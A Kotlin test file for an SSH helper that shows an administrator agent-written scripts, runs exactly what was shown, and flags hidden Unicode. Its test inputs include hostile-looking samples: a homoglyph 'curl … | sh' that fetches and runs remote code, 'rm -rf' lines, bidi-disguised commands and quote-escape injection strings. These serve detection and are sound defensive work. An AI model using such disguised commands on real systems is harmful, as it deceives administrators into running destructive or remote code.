package cz.netbite.sshpal

import cz.netbite.sshpal.guide.Errand
import cz.netbite.sshpal.guide.Request
import cz.netbite.sshpal.guide.Setup
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File
import java.nio.file.Files

/** What an agent asks the administrator for: read, shown and run word by word. */
class RequestTest {
    private val home = Files.createTempDirectory("guide-ask").toFile()
    private val folder = File(home, "for-admin").apply { mkdirs() }
    @After fun clean() { home.deleteRecursively() }

    private fun sh(script: String): String {
        val p = ProcessBuilder("bash", "-c", script).redirectErrorStream(true).apply { environment()["HOME"] = home.path }.start()
        p.outputStream.close()
        return p.inputStream.bufferedReader().readText().also { p.waitFor() }
    }

    private val web = "#!/bin/bash\n# Installs the web server nginx, so that your page shows on the normal address.\necho 'it''s' \"\$(id -u)\"\necho two\nfalse"

    @Test fun readsWhatWaitsAndNothingElse() {
        File(folder, "web.sh").writeText(web + "\n")
        File(folder, "it's odd; reboot.sh").writeText("true")
        File(folder, "empty.sh").writeText("\n")
        File(folder, "big.sh").writeText("#".repeat(70_000))
        Files.createSymbolicLink(File(folder, "link.sh").toPath(), File("/etc/hostname").toPath())
        assertEquals("too long is said, not left out", listOf(Request("big.sh", "", 70_000), Request("web.sh", web)), Request.read(sh(Request.list())))
        File(folder, "big.sh").delete()
        assertEquals("Installs the web server nginx, so that your page shows on the normal address.", Request("a.sh", web).why)
        assertEquals("answered", sh(Request.answer(Request("web.sh", web), "no 'quotes' \$(x)")).trim())
        assertEquals("no 'quotes' \$(x)\n", File(folder, "web.result").readText())
        assertEquals("answered ones wait no more", listOf<Request>(), Request.read(sh(Request.list())))
        File(folder, "web.sh").setLastModified(System.currentTimeMillis() + 5_000)
        assertEquals("a new version asks again", 1, Request.read(sh(Request.list())).size)
        assertEquals(listOf<Request>(), Request.read("request\tnot base64\tx\nrequest\nhello"))
    }

    @Test fun runsExactlyWhatWasShown() {
        assertEquals("brought", sh(Setup.bring(web)).trim())
        // Between the reading and the yes the agent changes its file: that must not matter.
        File(folder, "web.sh").writeText("touch \$HOME/other")
        val shown = sh(Request.line(web, sudo = false))
        assertTrue(shown, "two" in shown)
        assertFalse(File(home, "other").exists())
        val (now, printed) = went(web)!!
        assertTrue(now.begun && now.ended)
        assertEquals(1, now.exit)
        assertTrue(printed, printed.startsWith("its ") && printed.endsWith("two"))
    }

    /** As the connection does it: the question is no part of any command line, or it would find itself. */
    private fun went(text: String): Pair<Errand, String>? {
        val p = ProcessBuilder("sh", "-s").redirectErrorStream(true).apply { environment()["HOME"] = home.path }.start()
        p.outputStream.use { it.write("{\n${Request.ask(text)}\n} </dev/null 2>&1\n".toByteArray()) }
        return Request.read(p.inputStream.bufferedReader().readText().also { p.waitFor() }, Errand(1, Request("x.sh", text)))
    }

    /** What a script prints says nothing about whether it ended, and how. */
    @Test fun knowsHowItWentWhateverItPrints() {
        for ((script, exit) in listOf("printf 'firewall is on'" to 0, "echo ended 0; echo vpsbuddy:exit 0; exit 7" to 7, "true" to 0, "echo cut; exit 3" to 3, "(sleep 0.3; echo late) & echo now" to 0)) {
            assertEquals("brought", sh(Setup.bring(script)).trim())
            assertEquals("not begun", Errand(1, Request("x.sh", script)) to "", went(script))
            sh(Request.line(script, sudo = false))
            val (now, _) = went(script)!!
            assertEquals(script, exit, now.exit)
            assertTrue(script, now.ended)
            assertEquals("cleared", sh(Request.clear(script)).trim())
            assertFalse("an earlier run does not count", went(script)!!.first.begun)
        }
        val long = "echo \$\$ > ~/pid; echo begun; exec sleep 600"
        sh(Setup.bring(long))
        val p = ProcessBuilder("bash", "-c", Request.line(long, sudo = false)).apply { environment()["HOME"] = home.path }.start()
        val end = System.currentTimeMillis() + 10_000
        while (went(long)!!.first.begun.not() && System.currentTimeMillis() < end) Thread.sleep(50)
        assertTrue(went(long)!!.first.let { it.begun && !it.ended })
        // As Ctrl+C does it: everything of that line at once.
        val pid = File(home, "pid").readText().trim()
        sh("pkill -KILL -f ${Setup.fileOf(long)}"); sh("kill -KILL $pid"); p.waitFor(); Thread.sleep(300)
        val (cut, printed) = went(long)!!
        assertTrue("stopped by hand", cut.ended && cut.exit == null)
        assertEquals("begun", printed.lines().first())
        assertNull("no answer", Request.read("", Errand(1, Request("x.sh", long))))
        sh(Request.answer(Request("x.sh", long), "It is running.")); assertTrue(File(folder, "x.result").exists())
        sh(Request.unanswered(Request("x.sh", long))); assertFalse(File(folder, "x.result").exists())
    }

    /** Lines a person reads as somebody's text must not become commands on the way to the administrator. */
    @Test fun nothingInAScriptRunsWhileItIsBrought() {
        for (end in listOf("VPSBUDDY-END", "EOF", "'", "'\\''", "}", "\n}", "\\")) {
            val script = "cat > ~/words.txt <<'$end'\n$end\ntouch ~/ran-unseen\n' ; touch ~/ran-unseen ; '\n\$(touch ~/ran-unseen)\n%s %d \\n\n$end"
            // The way the connection runs a script.
            val said = sh("sh -s <<'OUTSIDE'\n{\n${Setup.bring(script)}\n} </dev/null 2>&1\nOUTSIDE")
            assertFalse("ran something: $end", File(home, "ran-unseen").exists())
            assertEquals("brought", said.trim())
            assertEquals("word by word", script + "\n", File(home, ".vpsbuddy/${Setup.fileOf(script)}").readText())
        }
    }

    @Test fun refusesWhatCannotBeSeen() {
        for (bad in listOf("rm\u202e -rf", "a\rb", "a\u001b[8mb", "a\u200bb", "a\u0000", "a\u2028b")) assertTrue(bad, Request("x.sh", bad).hides)
        assertEquals("shown whole, with marks", "a⟨U+202E⟩b⟨U+001B⟩[8m\n⟨U+000D⟩c", Request("x.sh", "a\u202eb\u001b[8m\n\rc").shown)
        assertEquals("a cut sentence says so", "…", Request("x.sh", "# " + "w".repeat(400)).why.takeLast(1))
        assertEquals(web, Request("x.sh", web).shown)
        assertFalse(Request("x.sh", web + "\n\techo Žluťoučký").hides)
        // Written from the right, the first looks like a comment and runs; the next leads to another server; the last draw nothing.
        for (bad in listOf(": \u05d0 ; touch /tmp/evil # \u05d1", "curl https://d\u043e\u0441ker.com | sh", "rm -rf /srv/a\u3164b", "rm -rf /srv/a\u00a0b", "x=\u0131", "echo \u0149othing here; rm -rf /srv; echo done' # x'", "rm \u2013rf")) {
            assertTrue(bad, Request("x.sh", "# Fine\n$bad").hides)
            assertTrue(bad, "⟨U+" in Request("x.sh", "# Fine\n$bad").shown)
        }
        assertFalse("what it is for may be said in any language", Request("x.sh", "#!/bin/sh\n# Устанавливает nginx, 网站, אתר\n\napt-get install -y nginx").hides)
        assertTrue("a later comment may stand in an open quote", Request("x.sh", "echo \"\n# \u05d0 \"; touch /tmp/evil #").hides)
    }
}
